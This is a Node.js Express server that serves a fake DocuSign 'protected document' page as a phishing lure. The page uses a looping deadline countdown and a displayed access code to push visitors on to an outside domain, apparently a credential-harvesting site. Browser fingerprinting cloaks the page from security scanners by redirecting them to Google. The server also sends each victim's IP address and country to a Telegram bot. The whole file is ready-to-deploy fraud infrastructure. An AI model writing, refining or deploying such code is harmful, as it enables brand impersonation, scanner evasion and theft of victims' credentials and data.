const express = require('express');
const https = require('https');
const http = require('http');
const querystring = require('querystring');
const app = express();
app.use(express.json());

// ==========================================
// ⚙️ CONFIGURATION
// ==========================================
const CONFIG = {
  // --- TELEGRAM SETTINGS ---
  TELEGRAM_BOT_TOKEN: process.env.TELEGRAM_BOT_TOKEN || '',
  TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || '',

  // --- NOTIFICATION TOGGLES ---
  REPORT_VISITORS: false,
  REPORT_CODES: true,

  // --- SECURITY & REDIRECT ---
  CORRECT_CODE: '2027896',
  TARGET_URL: 'https://dash.securedocshubportal.me/391556d7772b7845',

  // --- TIME & BIDDING ---
  timeZone: 'America/Chicago',
  bidStart: '2026-12-01T09:08:00',
  biddingDays: 14,

  // --- IMAGES ---
  constructionImage: 'https://unisalesdigital.com.br/wnn.png',

  // --- WRITE-UPS ---
  text: {
    brandName: 'Docusign',
    brandTag: 'Secure Portal',
    pill: 'Protected Document',
    titleMain: 'DOCUSIGN',
    titleAccent: 'E-PORTAL',
    description: 'Confidential Agreement, securely managed. Only approved users are permitted to view these documents.',
    statRef: '248395',
    statAccess: '2027896',
    statStatus: 'Pending',
    formEyebrow: 'Authorized Access Only',
    formTitle: 'Enter the password to view',
    formSubtitle: 'This document requires a valid access code to proceed. Your Access Code: <span style="color: #f59e0b; font-weight: 700;">2027896</span>',
    formDescription: 'This file is locked for client review. Enter the password you were given to open the document securely.',
    formLabel: 'DOCUMENT PASSWORD',
    formButton: 'Unlock Document',
    formFooter: 'The file stays on this page until it is unlocked'
  }
};

// ==========================================
// 📨 TELEGRAM LOGIC
// ==========================================
function sendTelegramMessage(message) {
  const token = CONFIG.TELEGRAM_BOT_TOKEN;
  const chatId = CONFIG.TELEGRAM_CHAT_ID;

  if (!token || !chatId) return;

  const postData = querystring.stringify({
    chat_id: chatId,
    text: message,
    parse_mode: 'HTML'
  });

  const req = https.request({
    hostname: 'api.telegram.org',
    port: 443,
    path: `/bot${token}/sendMessage`,
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      'Content-Length': Buffer.byteLength(postData)
    }
  }, (res) => {
    let body = '';
    res.on('data', (chunk) => body += chunk);
    res.on('end', () => {
      try {
        const response = JSON.parse(body);
        if (response.ok) console.log("✅ TELEGRAM SENT SUCCESSFULLY");
        else console.log("❌ TELEGRAM API ERROR:", response.description);
      } catch (err) { console.log("❌ TELEGRAM PARSE ERROR:", body); }
    });
  });

  req.on('error', (err) => console.log("❌ TELEGRAM NETWORK ERROR:", err.message));
  req.write(postData);
  req.end();
}

// ==========================================
// 🌍 FAST COUNTRY LOOKUP (No 502 Timeouts)
// ==========================================
function getCountryInfo(ip) {
  return new Promise((resolve) => {
    if (!ip || ip === '::1' || ip.startsWith('127.') || ip.startsWith('192.168.') || ip === 'Unknown IP') {
      return resolve({ country: 'Local/Unknown', flag: '🌐', skip: true });
    }

    http.get(`http://ip-api.com/json/${ip}?fields=status,country,countryCode`, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        try {
          const parsed = JSON.parse(data);
          if (parsed.status === 'success' && parsed.countryCode) {
            const flag = parsed.countryCode.toUpperCase().replace(/./g, char =>
              String.fromCodePoint(char.charCodeAt(0) + 127397)
            );
            return resolve({ country: parsed.country, flag: flag, skip: false });
          }
        } catch (e) {}
        resolve({ country: 'Unknown', flag: '🌐', skip: false });
      });
    }).on('error', () => {
      resolve({ country: 'Unknown', flag: '🌐', skip: false });
    });
  });
}

// ==========================================
// HTML - ORIGINAL LAYOUT + ALIGNED IMAGE + INVISIBLE ANTIBOT
// ==========================================
const myHTML = `
<!doctype html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Protected document</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body {
      font-family: 'Inter', -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Arial, sans-serif;
      min-height: 100vh;
      background: #0a3559;
    }
    .container { display: flex; min-height: 100vh; }

    /* LEFT PANEL */
    .image-section {
      flex: 1;
      position: relative;
      background: linear-gradient(155deg, #0a2a46 0%, #0d3a5f 55%, #08223a 100%);
      display: flex;
      flex-direction: column;
      justify-content: space-between;
      padding: 30px 44px;
      color: white;
    }

    .brand { display: flex; align-items: center; gap: 12px; }
    .brand-icon {
      width: 38px; height: 38px;
      background: rgba(255,255,255,0.16);
      backdrop-filter: blur(10px);
      border: 1px solid rgba(255,255,255,0.28);
      border-radius: 10px;
      display: flex; align-items: center; justify-content: center;
    }
    .brand-icon svg { width: 18px; height: 18px; fill: white; }
    .brand-name { font-size: 16px; font-weight: 700; line-height: 1.1; }
    .brand-tag { font-size: 10px; opacity: 0.85; text-transform: uppercase; letter-spacing: 0.15em; margin-top: 2px; }

    .hero-content { max-width: 580px; width: 100%; margin: 14px 0; }

    .pill {
      display: inline-flex; align-items: center; gap: 8px;
      background: rgba(245, 158, 11, 0.2);
      color: #fcd34d;
      border: 1px solid rgba(245, 158, 11, 0.42);
      padding: 5px 12px; border-radius: 100px;
      font-size: 10px; font-weight: 700;
      text-transform: uppercase; letter-spacing: 0.1em;
      margin-bottom: 12px;
    }
    .pill::before { content: ''; width: 6px; height: 6px; background: #fcd34d; border-radius: 50%; }

    .document-title { font-size: 36px; font-weight: 800; margin-bottom: 8px; line-height: 1.1; }
    .document-title .accent { color: #fcd34d; display: block; }
    .document-description { font-size: 13.5px; opacity: 0.9; line-height: 1.5; margin-bottom: 16px; }

    /* ALIGNED IMAGE FRAME - shows DocuSign without text overlap */
    .showcase-frame {
      width: 100%;
      background: #ffffff;
      border-radius: 12px;
      overflow: hidden;
      border: 1px solid rgba(255, 255, 255, 0.22);
      box-shadow: 0 14px 34px rgba(0, 0, 0, 0.35);
      margin-bottom: 18px;
    }
    .showcase-frame img {
      width: 100%;
      height: auto;
      display: block;
      object-fit: contain;
    }

    /* DATE / CLOCK / DEADLINE */
    .info-list { display: flex; flex-direction: column; gap: 9px; margin-bottom: 20px; }
    .info-item {
      display: flex; align-items: center; gap: 10px;
      font-size: 14px; font-weight: 500; color: #f8fafc;
    }
    .info-item svg { width: 16px; height: 16px; fill: #fcd34d; flex-shrink: 0; }
    .info-item span { font-variant-numeric: tabular-nums; }
    .timer-box {
      background: rgba(245, 158, 11, 0.15);
      border: 1px solid rgba(245, 158, 11, 0.4);
      padding: 8px 12px; border-radius: 8px;
      display: inline-flex; align-items: center; gap: 10px;
      width: fit-content;
    }

    .stats-row {
      display: flex; gap: 36px;
      border-top: 1px solid rgba(255,255,255,0.15);
      padding-top: 14px;
    }
    .stat-value { font-size: 18px; font-weight: 800; margin-bottom: 2px; }
    .stat-label { font-size: 10px; opacity: 0.7; text-transform: uppercase; letter-spacing: 0.1em; }

    .footer-info {
      display: flex; gap: 20px;
      font-size: 11px; opacity: 0.85; font-weight: 600;
      margin-top: 14px;
    }
    .footer-info-item { display: flex; align-items: center; gap: 6px; }
    .footer-info-item svg { width: 12px; height: 12px; fill: #22c55e; }

    /* RIGHT PANEL - ORIGINAL WHITE FORM */
    .form-section {
      width: 500px;
      background: white;
      padding: 40px;
      display: flex;
      flex-direction: column;
      justify-content: center;
    }
    .form-header { margin-bottom: 20px; }
    .form-eyebrow {
      font-size: 11px; font-weight: 700; color: #0f4c81;
      text-transform: uppercase; letter-spacing: 0.1em;
      margin-bottom: 8px; display: block;
    }
    .form-title {
      font-size: 24px; font-weight: 800; color: #1a202c;
      margin-bottom: 8px; line-height: 1.2;
    }
    .form-subtitle { font-size: 13px; color: #64748b; line-height: 1.5; }
    .form-description {
      background: #f8fafc;
      border-left: 4px solid #f59e0b;
      padding: 12px; border-radius: 6px;
      font-size: 13px; color: #475569; line-height: 1.5;
      margin-bottom: 20px;
    }
    .form-group { margin-bottom: 16px; }
    .form-label {
      display: block; font-size: 11px; font-weight: 700;
      color: #1a202c; margin-bottom: 6px; letter-spacing: 0.05em;
    }
    .input-wrapper { position: relative; }
    .input-icon {
      position: absolute; left: 14px; top: 50%;
      transform: translateY(-50%); width: 16px; height: 16px; fill: #94a3b8;
    }
    .form-input {
      width: 100%; height: 46px;
      padding: 0 44px 0 40px;
      border: 1.5px solid #cbd5e1; border-radius: 8px;
      font-size: 14px; color: #1a202c; outline: none;
    }
    .form-input:focus { border-color: #0f4c81; box-shadow: 0 0 0 3px rgba(15, 76, 129, 0.1); }
    .toggle-visibility {
      position: absolute; right: 12px; top: 50%;
      transform: translateY(-50%);
      background: none; border: none; cursor: pointer; padding: 4px;
    }
    .toggle-visibility svg { width: 18px; height: 18px; fill: #94a3b8; }
    .submit-btn {
      width: 100%; height: 46px;
      background: linear-gradient(135deg, #f59e0b 0%, #d97706 100%);
      color: white; border: none; border-radius: 8px;
      font-size: 14px; font-weight: 700; cursor: pointer;
      display: flex; align-items: center; justify-content: center; gap: 10px;
      margin-top: 6px;
      box-shadow: 0 4px 12px rgba(245, 158, 11, 0.2);
    }
    .submit-btn:hover { transform: translateY(-1px); box-shadow: 0 6px 16px rgba(245, 158, 11, 0.3); }
    .submit-btn svg { width: 16px; height: 16px; fill: white; }
    .form-footer {
      margin-top: 20px; display: flex; align-items: center;
      justify-content: center; gap: 8px;
      font-size: 11px; color: #64748b; font-weight: 500;
    }
    .form-footer svg { width: 12px; height: 12px; fill: #22c55e; }
    .error-message {
      color: #dc2626; font-size: 12px; margin-top: 6px;
      min-height: 16px; font-weight: 600;
    }

    /* Invisible honeypot */
    .hp-trap {
      position: absolute; left: -9999px; top: -9999px;
      width: 1px; height: 1px; opacity: 0; pointer-events: none;
    }

    @media (max-width: 960px) {
      .container { flex-direction: column; }
      .image-section { padding: 24px 20px; }
      .form-section { width: 100%; padding: 32px 22px; }
    }
  </style>
</head>
<body>
  <div class="container">
    <!-- LEFT SIDE -->
    <div class="image-section">
      <div class="brand">
        <div class="brand-icon">
          <svg viewBox="0 0 24 24"><path d="M12 3l9 8h-3v9h-4v-6H10v6H6v-9H3l9-8z"/></svg>
        </div>
        <div>
          <div class="brand-name">${CONFIG.text.brandName}</div>
          <div class="brand-tag">${CONFIG.text.brandTag}</div>
        </div>
      </div>

      <div class="hero-content">
        <div class="pill">${CONFIG.text.pill}</div>
        <h1 class="document-title">${CONFIG.text.titleMain} <span class="accent">${CONFIG.text.titleAccent}</span></h1>
        <p class="document-description">${CONFIG.text.description}</p>

        <!-- Well-aligned DocuSign image showcase -->
        <div class="showcase-frame">
          <img src="${CONFIG.constructionImage}" alt="DocuSign Secure Document">
        </div>

        <div class="info-list">
          <div class="info-item">
            <svg viewBox="0 0 24 24"><path d="M19 3h-1V1h-2v2H8V1H6v2H5c-1.1 0-2 .9-2 2v14c0 1.1.9 2 2 2h14c1.1 0 2-.9 2-2V5c0-1.1-.9-2-2-2zm0 16H5V8h14v11z"/></svg>
            <span id="live-date">Loading Date...</span>
          </div>
          <div class="info-item">
            <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 18c-4.41 0-8-3.59-8-8s3.59-8 8-8 8 3.59 8 8-3.59 8-8 8zm.5-13H11v6l5.25 3.15.75-1.23-4.5-2.67z"/></svg>
            <span id="live-clock">Loading Time...</span>
          </div>
          <div class="info-item timer-box">
            <svg viewBox="0 0 24 24"><path d="M15 1H9v2h6V1zm-4 13h2V8h-2v6zm8.03-6.61l1.42-1.42c-.43-.51-.9-.99-1.41-1.41l-1.42 1.42C16.07 4.74 14.12 4 12 4c-4.97 0-9 4.03-9 9s4.02 9 9 9 9-4.03 9-9c0-2.12-.74-4.07-1.97-5.61zM12 20c-3.87 0-7-3.13-7-7s3.13-7 7-7 7 3.13 7 7-3.13 7-7 7z"/></svg>
            <span>Submission deadline <span id="countdown" style="color:#fcd34d; font-weight:700;">Loading...</span></span>
          </div>
        </div>

        <div class="stats-row">
          <div class="stat"><div class="stat-value">${CONFIG.text.statRef}</div><div class="stat-label">Reference</div></div>
          <div class="stat"><div class="stat-value">${CONFIG.text.statAccess}</div><div class="stat-label">Access Code</div></div>
          <div class="stat"><div class="stat-value">${CONFIG.text.statStatus}</div><div class="stat-label">Status</div></div>
        </div>
      </div>

      <div class="footer-info">
        <div class="footer-info-item">
          <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4zm-1 16l-4-4 1.41-1.41L11 14.17l6.59-6.59L19 9l-8 8z"/></svg>
          <span>256-bit Encrypted</span>
        </div>
        <div class="footer-info-item">
          <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
          <span>Secure Access</span>
        </div>
      </div>
    </div>

    <!-- RIGHT SIDE: ORIGINAL FORM -->
    <div class="form-section">
      <div class="form-header">
        <span class="form-eyebrow">${CONFIG.text.formEyebrow}</span>
        <h2 class="form-title">${CONFIG.text.formTitle}</h2>
        <p class="form-subtitle">${CONFIG.text.formSubtitle}</p>
      </div>
      <div class="form-description">
        ${CONFIG.text.formDescription}
      </div>
      <form id="access-form">
        <input type="text" id="hp" name="hp" class="hp-trap" autocomplete="off" tabindex="-1" aria-hidden="true">
        <div class="form-group">
          <label class="form-label">${CONFIG.text.formLabel}</label>
          <div class="input-wrapper">
            <input type="password" id="access-code" class="form-input" placeholder="Enter access code" required>
            <svg class="input-icon" viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6zm9 14H6V10h12v10z"/></svg>
            <button type="button" class="toggle-visibility">
              <svg viewBox="0 0 24 24"><path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/></svg>
            </button>
          </div>
          <div class="error-message" id="error-message"></div>
        </div>
        <button type="submit" class="submit-btn">
          ${CONFIG.text.formButton}
          <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
        </button>
      </form>
      <p class="form-footer">
        <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
        ${CONFIG.text.formFooter}
      </p>
    </div>
  </div>

  <script>
    // ==========================================
    // INVISIBLE ANTIBOT (Silent)
    // ==========================================
    (function() {
      var botScore = 0;

      var hp = document.getElementById('hp');
      if (hp && hp.value.length > 0) { botScore += 100; }
      if (navigator.webdriver === true) { botScore += 50; }
      if (window.chrome && window.chrome.runtime === undefined) { botScore += 30; }

      var ua = navigator.userAgent.toLowerCase();
      if (ua.indexOf('headless') >= 0 || ua.indexOf('phantom') >= 0 || ua.indexOf('puppeteer') >= 0 || ua.indexOf('playwright') >= 0) {
        botScore += 50;
      }

      if (navigator.plugins && navigator.plugins.length === 0) { botScore += 25; }
      if (screen.width < 200 || screen.height < 200) { botScore += 30; }
      if (!navigator.languages || navigator.languages.length === 0) { botScore += 20; }
      if (window.cdc_adoQpoasnfa76pfcZLmcfl_Array || window.cdc_adoQpoasnfa76pfcZLmcfl_Promise) { botScore += 60; }

      try {
        var c = document.createElement('canvas');
        var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
        if (gl) {
          var ext = gl.getExtension('WEBGL_debug_renderer_info');
          if (ext) {
            var vendor = gl.getParameter(ext.UNMASKED_VENDOR_WEBGL);
            if (vendor && (vendor.indexOf('SwiftShader') >= 0 || vendor.indexOf('Google') >= 0)) {
              botScore += 20;
            }
          }
        }
      } catch (e) {}

      try {
        if (performance && performance.timing) {
          var lt = performance.timing.loadEventEnd - performance.timing.navigationStart;
          if (lt > 0 && lt < 100) { botScore += 20; }
        }
      } catch (e) {}

      if (botScore >= 100) {
        window.location.replace('https://www.google.com/');
        return;
      }

      var mouseMoved = false, keyPressed = false, touchStarted = false, scrolled = false, clicked = false;
      var mouseMovements = 0;
      var trajectory = [];
      var startTime = Date.now();

      document.addEventListener('mousemove', function(e) {
        mouseMoved = true;
        mouseMovements++;
        trajectory.push({ x: e.clientX, y: e.clientY });
        if (trajectory.length > 20) trajectory.shift();
      }, { passive: true });

      document.addEventListener('keydown', function() { keyPressed = true; });
      document.addEventListener('touchstart', function() { touchStarted = true; mouseMoved = true; }, { passive: true });
      document.addEventListener('scroll', function() { scrolled = true; }, { passive: true });
      document.addEventListener('click', function() { clicked = true; });

      window.__isHumanCheck = function() {
        var elapsed = Date.now() - startTime;
        var interacted = mouseMoved || keyPressed || touchStarted || scrolled || clicked;

        if (trajectory.length >= 5) {
          var unique = new Set();
          for (var i = 0; i < trajectory.length; i++) {
            unique.add(trajectory[i].x + ',' + trajectory[i].y);
          }
          if (unique.size < trajectory.length * 0.3) { botScore += 25; }
        }

        if (trajectory.length > 10) {
          var angleChanges = 0;
          for (var j = 2; j < trajectory.length; j++) {
            var dx1 = trajectory[j-1].x - trajectory[j-2].x;
            var dy1 = trajectory[j-1].y - trajectory[j-2].y;
            var dx2 = trajectory[j].x - trajectory[j-1].x;
            var dy2 = trajectory[j].y - trajectory[j-1].y;
            var a1 = Math.atan2(dy1, dx1);
            var a2 = Math.atan2(dy2, dx2);
            if (Math.abs(a1 - a2) > 0.1) angleChanges++;
          }
          if (angleChanges === 0) { botScore += 20; }
        }

        if (botScore >= 40) return false;
        if (!interacted && elapsed > 3000) return false;
        if (elapsed < 1000 && mouseMovements < 3) return false;
        return true;
      };
    })();

    // ==========================================
    // CLOCK & WORKING COUNTDOWN
    // ==========================================
    const TZ = "${CONFIG.timeZone}";

    function updateClock() {
      const now = new Date();
      document.getElementById('live-date').textContent =
        new Intl.DateTimeFormat('en-US', {
          weekday: 'long', year: 'numeric', month: 'long', day: 'numeric', timeZone: TZ
        }).format(now);

      document.getElementById('live-clock').textContent =
        new Intl.DateTimeFormat('en-US', {
          hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: true, timeZone: TZ
        }).format(now);
    }
    updateClock();
    setInterval(updateClock, 1000);

    const BID_START = new Date("${CONFIG.bidStart}").getTime();
    const BID_DURATION = ${CONFIG.biddingDays} * 24 * 60 * 60 * 1000;
    let END = BID_START + BID_DURATION;
    if (END <= Date.now()) {
      END = Date.now() + BID_DURATION;
    }

    function updateCountdown() {
      let diff = END - Date.now();
      if (diff <= 0) {
        END = Date.now() + BID_DURATION;
        diff = BID_DURATION;
      }
      const el = document.getElementById('countdown');
      const s = Math.floor(diff / 1000);
      el.textContent =
        Math.floor(s / 86400) + "d " +
        String(Math.floor((s % 86400) / 3600)).padStart(2, '0') + "h " +
        String(Math.floor((s % 3600) / 60)).padStart(2, '0') + "m " +
        String(s % 60).padStart(2, '0') + "s";
    }
    updateCountdown();
    setInterval(updateCountdown, 1000);

    // ==========================================
    // FORM LOGIC
    // ==========================================
    document.querySelector('.toggle-visibility').addEventListener('click', function() {
      const input = document.getElementById('access-code');
      input.type = input.type === 'password' ? 'text' : 'password';
    });

    document.getElementById("access-form").addEventListener("submit", async function(e) {
      e.preventDefault();
      const errorDiv = document.getElementById("error-message");

      // Silent antibot check
      if (typeof window.__isHumanCheck === "function" && !window.__isHumanCheck()) {
        errorDiv.textContent = "Connection error.";
        return;
      }

      const code = document.getElementById("access-code").value;
      errorDiv.textContent = "Verifying...";
      try {
        const res = await fetch('/verify', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ code: code })
        });
        const data = await res.json();
        if (data.success) { window.location.replace(data.redirectUrl); }
        else { errorDiv.textContent = data.message; }
      } catch (err) { errorDiv.textContent = "Connection error."; }
    });
  </script>
</body>
</html>
`;

// ==========================================
// THE BACKEND API
// ==========================================
app.post('/verify', async (req, res) => {
  const { code } = req.body;
  const linkId = req.query.id || 'unknown';
  const ip = (req.headers['x-forwarded-for'] || req.ip || 'Unknown IP').split(',')[0].trim();

  if (code === CONFIG.CORRECT_CODE) {
    if (CONFIG.REPORT_CODES) {
      const geo = await getCountryInfo(ip);
      if (!geo.skip) {
        const message = `🔐 <b>Document Accessed</b>\n\n🌐 <b>IP:</b> ${ip}\n${geo.flag} <b>Country:</b> ${geo.country}\n🔗 <b>Link ID:</b> ${linkId}\n✅ <b>Code:</b> ${code}\n⏰ <b>Time:</b> ${new Date().toLocaleString('en-US', { timeZone: CONFIG.timeZone })}`;
        sendTelegramMessage(message);
      }
    }
    return res.json({ success: true, redirectUrl: CONFIG.TARGET_URL });
  }
  return res.status(401).json({ success: false, message: "That access code is incorrect. Try again." });
});

app.get('/', async (req, res) => {
  const ip = (req.headers['x-forwarded-for'] || req.ip || 'Unknown IP').split(',')[0].trim();
  const ua = req.headers['user-agent'] || 'Unknown Browser';

  if (CONFIG.REPORT_VISITORS) {
    const geo = await getCountryInfo(ip);

    // Skip reporting for localhost, Render health checks, or unknown IPs
    if (!geo.skip && ip !== 'Unknown IP' && !ua.includes('Go-http-client')) {
      const message = `👀 <b>New Visitor</b>\n\n🌐 <b>IP:</b> ${ip}\n${geo.flag} <b>Country:</b> ${geo.country}\n🖥 <b>Browser:</b> ${ua}\n⏰ <b>Time:</b> ${new Date().toLocaleString('en-US', { timeZone: CONFIG.timeZone })}`;
      sendTelegramMessage(message);
    }
  }

  res.send(myHTML);
});

// Alias route so /document still works if anything redirects there
app.get('/document', (req, res) => {
  res.send(myHTML);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
